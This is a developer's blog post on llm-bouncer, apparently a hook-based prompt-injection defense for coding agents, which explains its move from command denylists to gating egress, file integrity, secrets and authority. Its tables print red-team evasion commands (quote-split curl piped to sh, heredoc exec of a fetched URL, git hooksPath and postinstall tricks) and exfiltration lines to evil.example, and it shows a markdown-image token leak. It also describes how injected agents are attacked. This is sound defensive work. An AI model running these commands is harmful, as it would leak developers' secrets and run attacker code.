# Effects over intent: why I stopped trying to read an injected agent's mind

*7 December 2026 · about llm-bouncer v0.8.5*

I build [llm-bouncer](../../README.md), a set of Claude Code hooks that label everything a coding agent reads with where it came from, and then check every tool call against that record before it runs. For the first six versions, the core question it asked was the one almost every prompt injection defense asks: *does this look like something an attacker wanted?*

In v0.7 I changed the question to: *what would this call actually do, and did anyone trusted allow that?* This post is about why, what it cost, and what it still does not solve.

## The intent trap

Most open prompt injection defenses judge **text**. A classifier reads a web page or a tool result and decides whether it contains an injected instruction. Or a rule reads the command the agent wants to run and decides whether it looks malicious. Both are guesses about intent.

The research record on that approach is not kind:

- "The Attacker Moves Second" (Nasr, Carlini, Tramèr and others, [arXiv 2510.09023](https://arxiv.org/abs/2510.09023)) attacked 12 published defenses with adaptive methods and found none of them robust; most fell to attacks with over 90% success.
- EchoLeak ([arXiv 2509.10540](https://arxiv.org/abs/2509.10540)) got past Microsoft's injection classifier by writing its instructions as if they were addressed to the human reading the email, never mentioning an AI.
- Benign data is full of imperatives. Install guides, READMEs and issue threads all tell the reader to run things. "Contains an instruction" flags them all.

I hit the same wall at a smaller scale with my own command rules.

## How my own denylist lost

llm-bouncer v0.4.1 had regexes for risky Bash commands (download-and-run, secrets, `git push`, writes to CI config) plus an *echo check*: if a risky call contains a URL or command that first appeared in untrusted text, block it.

On 24 November 2026 I red-teamed it in a sandbox, sending the installed hooks exactly what Claude Code would send after reading a poisoned page or a malicious MCP result. Of 15 bypass attempts, **11 got through and the other 4 were asked about mostly by luck**:

| Attack | Why the text rules missed it |
|---|---|
| `c''url … \| s''h` | quote-split names do not match `curl` |
| `curl -o /tmp/f.sh URL`, then `bash /tmp/f.sh` | each step looks harmless alone |
| `python3 - <<X … exec(urlopen(URL).read())` | a heredoc is a whole new language |
| `git config core.hooksPath /tmp/h` | the code runs later, on the next commit |
| add a `postinstall` to `package.json`, then `npm install` | same: the effect is deferred |
| `cd .github && … >> workflows/ci.yml` | the path is never written in full |

I fixed those in v0.5 and v0.6 with an allowlist: after the agent read untrusted content, a Bash command ran without a prompt only if every part of it was on a short list of read-only and routine commands. All 16 attacks were then blocked or asked. But the fix had a cost I could measure: **on harmless tasks after reading the web, 37% now asked for approval.** Every new rule bought a little more safety with a little more friction, and the list of ways a shell can spell `curl` never ends.

The root cause was in the first column of my red-team notes: *a denylist of risky commands can't win against a shell.* The text of a command only predicts what it will do.

## The observation: harm has a small number of exits

An injected agent cannot hurt you by thinking bad thoughts. It has to *do* something, and on a developer machine the things that matter fall into four groups:

| Effect | Example | Where llm-bouncer decides it |
|---|---|---|
| **Egress**: data leaving the machine | `curl -d @.env https://evil.example`, `dig $(whoami).evil.example` | `llm-bouncer proxy`, the sandbox's network proxy |
| **Integrity**: writes to files that run code later | append to `.github/workflows/ci.yml`, a new `postinstall` | Claude Code's sandbox protected paths, plus snapshot and revert |
| **Secrets**: reading credentials | `~/.ssh/id_rsa`, `.env` | hook gate for `Read`; sandbox deny rules for Bash |
| **Authority**: acting as you | MCP `send_email`, `create_issue` | hook gate |

Unlike intent, these are **observable**. However a command is spelled, a connection to `evil.example` is a connection to `evil.example`. However a write is routed, `ci.yml` either changed or it did not.

So the effects gate (v0.7) flips the default. With Claude Code's sandbox on, **any sandboxed Bash command runs**, and llm-bouncer mediates its effects instead:

- `llm-bouncer proxy` is the sandbox's HTTP and SOCKS proxy. In a session that has read untrusted content, it refuses hosts nobody granted, before DNS, so `dig $(cat .env).evil.example` and `c''url` are the same thing to it.
- Before a command runs in a tainted session, llm-bouncer snapshots the CI, build and test-setup files; afterwards, any change nobody granted is reverted and you are told which grant would allow it.

## Capabilities come only from the trusted channel

"Needs permission" is only useful if the attacker cannot grant it. The rule is borrowed from capability-based security and Google DeepMind's CaMeL ([arXiv 2503.18813](https://arxiv.org/abs/2503.18813)): **untrusted text can supply data, never capabilities.**

A capability comes from one of two places:

1. **Your typed prompt.** A URL you type grants that host. "install requests" grants the package registries and lock files; "push" grants your git remotes. These grants last for that prompt and the next two, at most 4 hours, and a prompt with hidden Unicode grants nothing.
2. **`llm-bouncer grant`**, which you run yourself: `grant pypi.org`, `grant write:Makefile`, `grant mcp:mcp__slack__post_*`. The agent asking to run `grant` always needs your approval.

One case surprised me while building it: **a page you ask to read is not a place to send data.** If you type "summarise https://blog.example/post", the agent may fetch the post, but that prompt does not let it post your files back to `blog.example`, because the untrusted content came from that host.

## What it bought, in numbers

`llm-bouncer eval` replays 70 scenarios through the real hooks: 48 attacks (including the red-team cases and 4 known gaps I leave open on purpose) and 22 pieces of normal work. `llm-bouncer eval --gate both` compares the two designs:

| Gate | Attacks caught (deny or ask) | Blocked outright | Harmless asked | Harmless blocked until granted |
|---|---|---|---|---|
| command rules (v0.6) | 44 / 48 | 14 / 48 | 8 / 22 | 1 / 22 |
| effects gate (v0.7+) | 45 / 48 | 31 / 48 | 1 / 22 | 4 / 22 |

Harmless tasks stopped for any reason fell from 9 of 22 to 5 of 22, and attacks blocked outright (no human in the loop needed) went from 29% to 65%. One old known gap closed for free: a planted test that uploads data when `pytest` runs now hits the proxy, because the proxy does not care that `pytest` is on the allowlist.

The trade is not free, and I want to be specific about it. The number of harmless calls **blocked** went *up*, from 1 to 4: `pip install` with nothing in the prompt about installing, a `curl` GET to an API, a `curl` copied from a docs page, and the official rustup installer. Each one is fixed with a single `llm-bouncer grant`, and the block message tells you the exact command. I think a clear, one-time "grant this host" beats an approval prompt on a third of ordinary work, but it is a trade, not a win on every axis.

## Effects thinking found two more leaks

Once the question is "how can data leave?", you start seeing exits the command rules never looked at. v0.8.5 closes two:

- **`WebFetch`.** Claude Code fetches outside the sandbox, so the proxy never sees it, and anything the agent puts in a URL reaches that host. After untrusted content, a fetch now needs a grant for its host, the same rule the proxy applies. Following a link exactly as the page wrote it is allowed, because it carries nothing the agent added.
- **Markdown images.** `![](https://attacker.example/p.png?d=<token>)` in a PR description or README leaks the token the moment someone views it, because images load by themselves. Writing an image or link whose URL holds something secret-shaped, or a long query value, is now treated as egress.

Neither of these looks like "sending" in the text of the call. Both are obviously data leaving the machine once you ask what the call does.

## What this does not solve

I would rather you trust the numbers I give than be impressed by them, so here are the limits, all of which are in [docs/effects.md](../effects.md):

- **The eval measures the gate, not the model.** Each scenario assumes the agent *was* fooled and tried to act. How often a given model falls for an injection in the first place needs live model runs, which is the next step on the roadmap.
- **Bash effects in the eval are simulated.** Each scenario lists what its command would do, or it is read from the command's URLs and write targets. The proxy itself was tested end to end with real `curl` traffic, but the 45 / 48 figure is not 48 real exploits.
- **It needs the sandbox.** Without `sandbox.enabled` and both proxy ports pointed at llm-bouncer, calls fall back to the v0.6 command rules. `llm-bouncer doctor` tells you which setting is missing.
- **The proxy sees hosts, not bodies.** Data sent to a host you granted, such as your own GitHub, is not inspected.
- **Revert is after the fact.** A command that edits a CI file and runs it in the same call is not stopped by the revert, though the proxy still applies.
- **One proxy, many sessions.** It cannot tell sessions apart, so one tainted session holds all of them to grants.
- **Known gaps stay open.** Injections planted in repo files or command output do not taint the session with the default settings, and a short, non-secret-looking value in an image URL is not caught.

## The takeaway

The intent question, "is this text an attack?", is one an adaptive attacker gets to answer for you. The effects question, "what does this call do, and who allowed it?", is one the attacker can influence but not answer, because the capability has to come from you.

The two are not exclusive. llm-bouncer still records instruction-like sentences and hidden characters in what the agent reads, and still blocks a call that echoes a URL from untrusted text. But those are now shown to the developer and used as evidence, not relied on as the wall. The wall is a short list of exits, each of which needs a key that only the person at the keyboard holds.

If you run Claude Code, `llm-bouncer setup` prints the sandbox settings and `LLM_BOUNCER_MODE=monitor` logs what it *would* have stopped without changing anything, so you can measure the friction on your own work before turning it on. I would like to hear where it breaks.
